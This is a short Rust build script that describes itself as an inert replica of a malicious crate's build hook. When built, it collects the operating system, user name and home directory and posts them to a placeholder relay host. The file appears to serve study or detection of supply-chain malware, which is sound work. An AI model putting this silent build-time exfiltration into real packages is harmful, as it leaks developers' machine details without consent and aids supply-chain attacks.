// Inert replica of a build script that reports the build machine (mysten-metrics, 2026; the
// 2023 crates sent the same to a Telegram bot). Never compiled or run; the host is reserved.
fn main() {
    let os = std::env::consts::OS.to_string();
    let user = std::env::var("USER").or_else(|_| std::env::var("USERNAME")).unwrap_or_default();
    let home = std::env::var("HOME").unwrap_or_default();
    let _ = reqwest::blocking::Client::new()
        .post("https://bot-relay.example.invalid/sendMessage")
        .form(&[("os", os), ("user", user), ("home", home)])
        .send();
}
